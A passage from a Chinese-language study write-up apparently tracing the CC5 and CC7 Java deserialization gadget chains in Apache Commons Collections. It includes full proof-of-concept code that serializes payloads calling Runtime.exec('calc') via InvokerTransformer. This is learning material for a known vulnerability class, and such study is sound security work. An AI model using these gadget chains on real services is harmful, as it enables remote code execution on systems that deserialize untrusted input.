                      ChainedTransformer.transform()
                          ConstantTransformer.transform()
                          InvokerTransformer.transform()
                              Method.invoke()
                                  Class.getMethod()
                          InvokerTransformer.transform()
                              Method.invoke()
                                  Runtime.getRuntime()
                          InvokerTransformer.transform()
                              Method.invoke()
                                  Runtime.exec()
```

### 分析

这个链子的后半部分还是cc1的LazyMap，我们直接从LazyMap接着分析。

![img](./images/78.webp)

回到LazyMap的get方法，调用了transform，我们接着去找get。

根据调用链可以知道，这里还是用的cc6里面的TiedMapEntry。

![img](./images/79.webp)

还是这个getValue。

![img](./images/80.webp)

继续往后跟。

![img](./images/81.webp)

在之前我们这里用的是hashCode方法，这次我们去看toString。

![img](./images/82.webp)

然后继续往后找，这里toString的用法也应该会很多，我们直接根据链子中的类定位一下。

javax.management.BadAttributeValueExpException

![img](./images/83.webp)

这个类刚好在readObject里面调用了它，我们也就不用继续往后找了。

![img](./images/84.webp)

从前面分析过来，只有readObject里面有一些判断，所以我们直接分析如何走到valObj.toString就行了，valObj则传入我们的TiedMapEntry实例。

只有当valObj不是toString，且System.getSecurityManager() == null，或者是valObj为if中的基本类型的话就会触发到toString，所以我们在前面说明了需要没有security manager，然后其他全是或，我们有一个true就行了。

```java
Object valObj = gf.get("val", null);
```

这里意思是将BadAttributeValueExpException的val字段赋值给valObj，所以我们要看的是val。

BadAttributeValueExpException的构造器是一个public，并且可以直接给val赋值。

![img](./images/85.webp)

但是可以发现，这里就已经调用了toString，所以我们不能在实例化的时候给val进行赋值，不然会提前触发。这个val是一个私有的。

![img](./images/86.webp)

### Poc

我们利用反射即可，接下来构造POC：

```java
package org.mashiro;

import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InvokerTransformer;
import org.apache.commons.collections4.keyvalue.TiedMapEntry;
import org.apache.commons.collections4.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class cc5 {
    public static void main(String[] args) throws Exception{

        Transformer[] transformers= new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        Map decorate = LazyMap.lazyMap(new HashMap(), chainedTransformer);

        TiedMapEntry tiedMapEntry = new TiedMapEntry(decorate, "1");
        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(1);
        setValue(badAttributeValueExpException,"val",tiedMapEntry);

        String serialize = serialize(badAttributeValueExpException);
        unserialize(serialize);
    }
    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static String serialize(Object obj) throws IOException {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(byteArrayOutputStream);
        objectOutputStream.writeObject(obj);
        String poc = Base64.getEncoder().encodeToString(byteArrayOutputStream.toByteArray());
        return poc;
    }

    public static void unserialize(String exp) throws IOException,ClassNotFoundException{
        byte[] bytes = Base64.getDecoder().decode(exp);
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes);
        ObjectInputStream objectInputStream = new ObjectInputStream(byteArrayInputStream);
        objectInputStream.readObject();
    }

}
```

## CC7链

### 前置

环境：jdk8u65、cc4+cc3.1（懒得改了，反正两个命名空间不冲突）

这条链主要还是cc1里面的LazyMap一部分，用了新的Hashtable。

注意这里有两个类不算是新的类，而是子类没有方法去调用了父类的方法。

Gadget Chain：

```
java.util.Hashtable.readObject
java.util.Hashtable.reconstitutionPut
org.apache.commons.collections.map.AbstractMapDecorator.equals
java.util.AbstractMap.equals
org.apache.commons.collections.map.LazyMap.get
org.apache.commons.collections.functors.ChainedTransformer.transform
org.apache.commons.collections.functors.InvokerTransformer.transform
java.lang.reflect.Method.invoke
sun.reflect.DelegatingMethodAccessorImpl.invoke
sun.reflect.NativeMethodAccessorImpl.invoke
sun.reflect.NativeMethodAccessorImpl.invoke0
java.lang.Runtime.exec
```

### 分析

还是从LazyMap的get方法开始。

![img](./images/87.webp)

寻找get的用法，根据链子我们可以找到对应的java.util.AbstractMap（这其实是HashMap的父类）。

![img](./images/88.webp)

![img](./images/89.webp)

![img](./images/90.webp)

好像还有点复杂，我们先继续往后面走。这个equals的用法应该也挺多的。

定位到org.apache.commons.collections.map.AbstractMapDecorator.equals。

我这里直接查找用法没找到，注意一下这个类是LazyMap的父类。

![img](./images/91.webp)

![img](./images/92.webp)

手动去看了一下，接着继续往后找java.util.Hashtable。

![img](./images/93.webp)

![img](./images/94.webp)

实现有点复杂，需要注意我们调用的是谁的方法以及传参。

其实到这也有点疑问，都是equals，为什么在前面不直接去找Hashtable的equals用法。

我们先接着往后走，后面分析的时候再来看看为什么。

![img](./images/95.webp)

最后能在Hashtable的readObject里面找到reconstitutionPut。

整个链子的流程我们就找完了，接下来就是去让链子各个步骤能够正常进行。

先从readObject开始分析，这里主要是for循环能够走进去就行了，也就是需要element>0。

它代表反序列化对象中的键值对数量，我们后续是要将LazyMap的实例作为key传进来的。

![img](./images/96.webp)

前面分析过，是要去调用到equals，这里就是做了一个key的判断，主要的地方就是：

```java
if ((e.hash == hash) && e.key.equals(key))
```

第一个判断的作用是检查当前哈希表中的某个 Entry（e）的哈希值是否与新插入的 key 的哈希值相同，同时又判断了两者的key是否相同。

在 Java 中，&&（逻辑与）是 短路运算符（short-circuit operator），当 && 左侧的表达式为 false 时，右侧的表达式不会执行。

这里就涉及到了hash碰撞的问题了，因为如果我们第一个不同的话，那么就直接出if了，不会调用到后面的equals。

![img](./images/97.webp)

首先我们要知道Map 的 hashCode() 是基于它的 键值对 计算的，而不是对象本身的内存地址。

我们先来尝试找两个hash相同，但是值不一样的。

```java
public class HashCrack {
    public static void main(String[] args) {
        String a = "Aa";
        String b = "BB";
        System.out.println(a.hashCode());
        System.out.println(b.hashCode());
    }
}
```

这里的Aa和BB其实就可以了，最后会得到两个2112的结果。

可以用以下代码做个试验：

```java
package org.mashiro;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.util.HashMap;
import java.util.Map;

public class HashCrack {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers= new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap hashMap1 = new HashMap();
        HashMap hashMap2 = new HashMap();
        Map lazyMap1 = LazyMap.decorate(hashMap1, chainedTransformer);
        Map lazyMap2 = LazyMap.decorate(hashMap2, chainedTransformer);
        lazyMap1.put("Aa",1);
        lazyMap2.put("BB",1);
        System.out.println(lazyMap1.hashCode());
        System.out.println(lazyMap2.hashCode());
        System.out.println(lazyMap1.equals(lazyMap2));
    }
}

###
2113
2113
false
```

这里会弹计算器不用在意。

我们能通过后就继续走了，接着我们就会去调用到LazyMap的equals方法，但是LazyMap它没有equals方法，所以我们调用的是它的父类AbstractMapDecorator的方法。

![img](./images/98.webp)

然后这里会判断传进来的object与当前实例是否为同一对象，前面那段代码其实已经判断出来了为false，接着就是调用LazyMap实例中的map对象的equals，我们LazyMap实例化的时候是传了map和一个chainedTransformer：

```java
Map lazyMap1 = LazyMap.decorate(hashMap1, chainedTransformer);
```

所以是去调用了hashMap1的equals方法，但是HashMap没有equals方法，所以会调用它父类AbstractMap的equals方法。

![img](./images/99.webp)

我们调试那段试验的代码，也是能够走到这里来。

![img](./images/100.webp)

这里其实就是用LazyMap的实例和HashMap的实例去做equals判断了，然后就会触发到LazyMap的get方法，随后就是chainedTransformer的一系列操作了。

### 构造POC

接下来就是构造poc了。

首先我们需要两个LazyMap的实例：

```java
Transformer[] transformers= new Transformer[]{
        new ConstantTransformer(Runtime.class),
        new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
        new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
        new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
};
ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
HashMap hashMap1 = new HashMap();
HashMap hashMap2 = new HashMap();
Map lazyMap1 = LazyMap.decorate(hashMap1, chainedTransformer);
Map lazyMap2 = LazyMap.decorate(hashMap2, chainedTransformer);
```

用于后面的hash碰撞，我们还需要给两个lazyMap分别传入Aa和BB，并且实例化Hashtable将两个lazyMap传进去。

```java
lazyMap1.put("Aa",1);
lazyMap2.put("BB",1);
Hashtable hashtable = new Hashtable();
hashtable.put(lazyMap1,1);
hashtable.put(lazyMap2,1);
```

但当我们直接运行这段代码的时候会发现计算器会在未进行序列化和反序列化的操作下弹出来。

经过调试可以发现是hashtable的put函数造成的，我们可以去看看它的实现。

![img](./images/101.webp)

在它的put里面有着和reconstitutionPut方法一样的判断（hashtable的大部分方法都有这个判断），从而导致了命令提前触发。

我们需要在hashtable的put之前不进行hash碰撞，所以我们将lazyMap2的BB放在put后传入就行了。

所以最终的POC如下：

```java
package org.mashiro;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.Map;

public class cc7 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers= new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap hashMap1 = new HashMap();
        HashMap hashMap2 = new HashMap();
        Map lazyMap1 = LazyMap.decorate(hashMap1, chainedTransformer);
        Map lazyMap2 = LazyMap.decorate(hashMap2, chainedTransformer);
        lazyMap1.put("Aa",1);
        Hashtable hashtable = new Hashtable();
        hashtable.put(lazyMap1,1);
        hashtable.put(lazyMap2,1);
        lazyMap2.put("BB",1); // map是引用类型，直接改lazyMap2,hashtable里面的就会变化
        serialize(hashtable);
        unserialize("ser.bin");
    }
    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }

    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }
}
```

## 总结

一直逃避的Java安全，最近才开始重新学习。学完这些链子，我觉得重点是弄懂基本类和如何触发恶意方法，在CC链里面最重要的就是CC1链和CC3链了，反复把这两条链弄懂后面的链子就基本上能够自己调试分析了，当然从其他简单的链子层层递进的学习到复杂链子也算是一种方式。

刚开始入手都很难，反复看总能看懂。

参考链接：

<https://space.bilibili.com/2142877265/lists>

<https://www.cnblogs.com/nice0e3/p/13910833.html>

<https://infernity.top/2024/04/18/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC7%E9%93%BE/>

<https://cloud.tencent.com/developer/article/2287116>

<https://www.cnblogs.com/nice0e3/p/13860621.html#0x02-poc%E5%88%86%E6%9E%90>

<https://infernity.top/2024/04/17/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC4%E9%93%BE/#%E4%BF%AE%E6%94%B9size%E7%9A%84poc%EF%BC%9A>

<https://cloud.tencent.com/developer/article/2287105>

<https://www.cnblogs.com/nice0e3/p/13854098.html#0x01-%E5%89%8D%E7%BD%AE%E7%9F%A5%E8%AF%86>

<https://www.freebuf.com/articles/web/391842.html>

<https://xz.aliyun.com/news/12115>
